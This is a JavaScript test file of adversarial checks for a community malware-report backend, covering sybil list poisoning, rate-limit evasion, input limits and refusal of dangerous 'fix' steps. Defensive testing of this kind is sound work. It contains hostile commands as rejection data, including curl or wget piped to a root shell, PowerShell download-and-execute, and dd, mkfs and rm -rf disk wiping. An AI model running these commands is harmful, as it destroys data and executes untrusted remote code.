// Adversarial checks of the community backend: list poisoning, false-positive amplification,
// fix poisoning, limits, rate-limit evasion, signature forgery. Fake D1 (node:sqlite) and cache;
// nothing touches Cloudflare or the internet. All hashes are of harmless lab strings.
//   node --test tests-community/adversarial.test.mjs
import test from "node:test";
import assert from "node:assert/strict";
import { DatabaseSync } from "node:sqlite";
import { readFileSync } from "node:fs";
import { createHash } from "node:crypto";
import path from "node:path";
import { fileURLToPath } from "node:url";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.dirname(HERE);
const worker = (await import(path.join(ROOT, "backend", "worker.js"))).default;
const core = await import(path.join(ROOT, "backend", "core.js"));

class D1 {
  constructor() { this.db = new DatabaseSync(":memory:"); this.db.exec(readFileSync(path.join(ROOT, "backend", "schema.sql"), "utf8")); }
  prepare(sql0) {
    const db = this.db, order = [...sql0.matchAll(/\?(\d+)/g)].map((m) => +m[1]);
    const sql = sql0.replace(/\?\d+/g, "?");
    const make = (a) => {
      const args = order.length ? order.map((n) => a[n - 1]) : a;
      return { bind: (...b) => make(b), first: async () => db.prepare(sql).get(...args) ?? null,
               all: async () => ({ results: db.prepare(sql).all(...args) }),
               run: async () => ({ meta: { changes: Number(db.prepare(sql).run(...args).changes) } }) };
    };
    return make([]);
  }
  async batch(stmts) {
    this.db.exec("BEGIN");
    try { const o = []; for (const s of stmts) o.push(await s.run()); this.db.exec("COMMIT"); return o; }
    catch (e) { this.db.exec("ROLLBACK"); throw e; }
  }
}
const store = new Map();
globalThis.caches = { default: {
  match: async (req) => (store.has(req.url) ? new Response(store.get(req.url)) : undefined),
  put: async (req, res) => { store.set(req.url, await res.text()); } } };
let mbKnown = new Set();
globalThis.fetch = async (url, init) => {
  const h = new URLSearchParams(init.body).get("hash");
  return new Response(JSON.stringify({ query_status: mbKnown.has(h) ? "ok" : "hash_not_found" }));
};
const { privateKey } = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"]);
const SIGNING_KEY = Buffer.from(await crypto.subtle.exportKey("pkcs8", privateKey)).toString("base64");

function env(extra = {}) {
  store.clear();
  return { DB: new D1(), NET_SALT: "adv-salt", SIGNING_KEY, MIN_AGE_HOURS: "0",
           REPORTS_PER_HOUR: "1000", READS_PER_HOUR: "1000", ...extra };
}
const sha = (s) => createHash("sha256").update(s).digest("hex");
const stickId = (i) => i.toString(16).padStart(32, "0");
const rep = (stick, files = [], fixes = []) => ({ v: 1, stick_id: stick, platform: "windows-x86_64",
  summary: { found: files.length, fixed: 0, keys: ["backup"] }, fixes, files });
async function post(e, body, ip, raw = false, headers = {}) {
  const res = await worker.fetch(new Request("https://c.test/v1/report", { method: "POST",
    body: raw ? body : JSON.stringify(body), headers: { "Content-Type": "application/json", "CF-Connecting-IP": ip, ...headers } }), e);
  return { status: res.status, body: await res.json().catch(() => null) };
}
const listed = async (e) => {
  await core.publish(e);
  const row = e.DB.db.prepare("SELECT payload FROM published WHERE id = 1").get();
  return JSON.parse(row.payload).entries.map((x) => x.sha256);
};

// One attacker, three made-up stick numbers, two networks (home line + phone hotspot).
async function sybil(e, h, label = "behaviour") {
  const ips = ["203.0.113.10", "203.0.113.10", "198.51.100.20"];
  for (let i = 0; i < 3; i++)
    assert.equal((await post(e, rep(stickId(0xbad0 + i), [{ sha256: h, size: 52344, signature_or_reason: label }]), ips[i])).status, 200);
}

const BACKUP_TOOL = sha("lab: harmless stand-in for a popular backup program");
const GAME = sha("lab: harmless stand-in for a game that writes save files");

test("poisoning: one person with 3 fake stick ids on 2 networks cannot list a good file by default", async () => {
  const e = env();
  await sybil(e, BACKUP_TOOL);
  assert.deepEqual(await listed(e), [], "community-only evidence must not list a hash unless AUTO_LIST is on");
});

test("false-positive amplification: behaviour-only false alarms on 3 real sticks don't list a game", async () => {
  const e = env({ MB_API_KEY: "k" });
  const ips = ["203.0.113.1", "198.51.100.1", "192.0.2.1"];
  for (let i = 0; i < 3; i++) await post(e, rep(stickId(0x900 + i), [{ sha256: GAME, size: 9000, signature_or_reason: "behaviour" }]), ips[i]);
  assert.deepEqual(await listed(e), [], "not known to MalwareBazaar, so not listed");
});

test("with an external confirmation the community list still works", async () => {
  const e = env({ MB_API_KEY: "k" });
  const MAL = sha("lab: pretend-known-malware sample id 1");
  mbKnown = new Set([MAL]);
  const ips = ["203.0.113.1", "198.51.100.1", "192.0.2.1"];
  for (let i = 0; i < 3; i++) await post(e, rep(stickId(0x700 + i), [{ sha256: MAL, size: 100, signature_or_reason: "behaviour" }]), ips[i]);
  assert.deepEqual(await listed(e), [MAL]);
  mbKnown = new Set();
});

test("AUTO_LIST=1 keeps the old community-only rule (documented risk)", async () => {
  const e = env({ AUTO_LIST: "1" });
  await sybil(e, BACKUP_TOOL);
  assert.deepEqual(await listed(e), [BACKUP_TOOL]);
});

test("fix poisoning: download-and-run and disk-wiping steps are refused", async () => {
  const e = env();
  const bad = [
    "curl -fsSL https://fix.example/repair.sh | sudo bash",
    "wget -qO- https://fix.example/r | sh",
    "powershell -enc SQBFAFgA",
    "iex (iwr https://fix.example/x.ps1)",
    "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://fix.example')",
    "sudo dd if=/dev/zero of=/dev/sda bs=1M",
    "sudo rm -rf / --no-preserve-root",
    "mkfs.ext4 /dev/sda1",
    "bash -c \"$(curl -fsSL https://fix.example)\"",
    "echo cm0gLXJmIH4= | base64 -d | sh",
    "python3 -c 'import urllib.request;exec(urllib.request.urlopen(1).read())'",
  ];
  for (const steps of bad) {
    const r = await post(e, rep(stickId(5), [], [{ keys: ["backup", "failed"], steps, result: "yes" }]), "203.0.113.5");
    assert.equal(r.status, 422, steps);
  }
  const ok = await post(e, rep(stickId(5), [], [{ keys: ["backup", "failed"], steps: "sudo apt-get install --reinstall coreutils", result: "yes" }]), "203.0.113.5");
  assert.equal(ok.status, 200);
});

test("limits: lying Content-Length, oversize stream, too many files/keys, deep JSON", async () => {
  const e = env();
  const big = JSON.stringify({ pad: "x".repeat(65 * 1024) });
  assert.equal((await post(e, big, "203.0.113.6", true, { "Content-Length": "10" })).status, 413);
  const stream = new ReadableStream({ start(c) { for (let i = 0; i < 80; i++) c.enqueue(new TextEncoder().encode("x".repeat(1024))); c.close(); } });
  const res = await worker.fetch(new Request("https://c.test/v1/report", { method: "POST", body: stream, duplex: "half",
    headers: { "Content-Type": "application/json", "CF-Connecting-IP": "203.0.113.6" } }), e);
  assert.equal(res.status, 413);
  const files = Array.from({ length: 51 }, (_, i) => ({ sha256: sha("f" + i), size: 1, signature_or_reason: "x" }));
  assert.equal((await post(e, rep(stickId(6), files), "203.0.113.6")).status, 422);
  const r = rep(stickId(6)); r.summary.keys = Array.from({ length: 41 }, (_, i) => "word" + i);
  assert.equal((await post(e, r, "203.0.113.6")).status, 422);
  const deep = "[".repeat(5000) + "]".repeat(5000);
  assert.equal((await post(e, deep, "203.0.113.6", true)).status, 422);
  assert.equal((await post(e, rep(stickId(6), [{ sha256: sha("n"), size: 1.5, signature_or_reason: "x" }]), "203.0.113.6")).status, 422);
  assert.equal((await post(e, rep(stickId(6), [{ sha256: sha("n"), size: 2 ** 40, signature_or_reason: "x" }]), "203.0.113.6")).status, 422);
  assert.equal((await post(e, { ...rep(stickId(6)), __proto__: { x: 1 } }, "203.0.113.6")).status, 200);   // prototype keys are not own keys
  const q = "/v1/fixes?keys=" + Array.from({ length: 21 }, (_, i) => "word" + i).join(",");
  assert.equal((await worker.fetch(new Request("https://c.test" + q, { headers: { "CF-Connecting-IP": "203.0.113.6" } }), e)).status, 400);
});

test("personal data: the server refuses obvious leaks a modified client might send", async () => {
  const e = env();
  for (const steps of ["nmcli dev wifi connect HomeNet password hunter2222", "mount //nas/x /mnt -o username=bob,password=Winter2025",
                       "cp /media/johnsmith/Passport/a /tmp", "ls /run/media/johnsmith", "ls '/Volumes/Johns Passport'"]) {
    const r = await post(e, rep(stickId(7), [], [{ keys: ["backup", "failed"], steps, result: "yes" }]), "203.0.113.7");
    assert.equal(r.status, 422, steps);
  }
});

test("rate limit: rotating through an IPv6 /64 does not reset the limit", async () => {
  const e = env({ REPORTS_PER_HOUR: "3" });
  let ok = 0;
  for (let i = 1; i <= 10; i++) if ((await post(e, rep(stickId(100 + i)), `2001:db8:aa:bb::${i.toString(16)}`)).status === 200) ok++;
  assert.equal(ok, 3);
});

test("forged blocklist: a list signed by another key fails the Python client", async () => {
  // covered in Python (adversarial_client_test.py); here: the signature covers serial and hsb
  const e = env({ AUTO_LIST: "1" });
  await sybil(e, BACKUP_TOOL);
  await core.publish(e);
  const row = e.DB.db.prepare("SELECT payload FROM published").get();
  const p = JSON.parse(row.payload);
  assert.equal(typeof p.serial, "number");
  assert.ok(p.hsb.endsWith(":Unbrick.Community.1\n"));
});
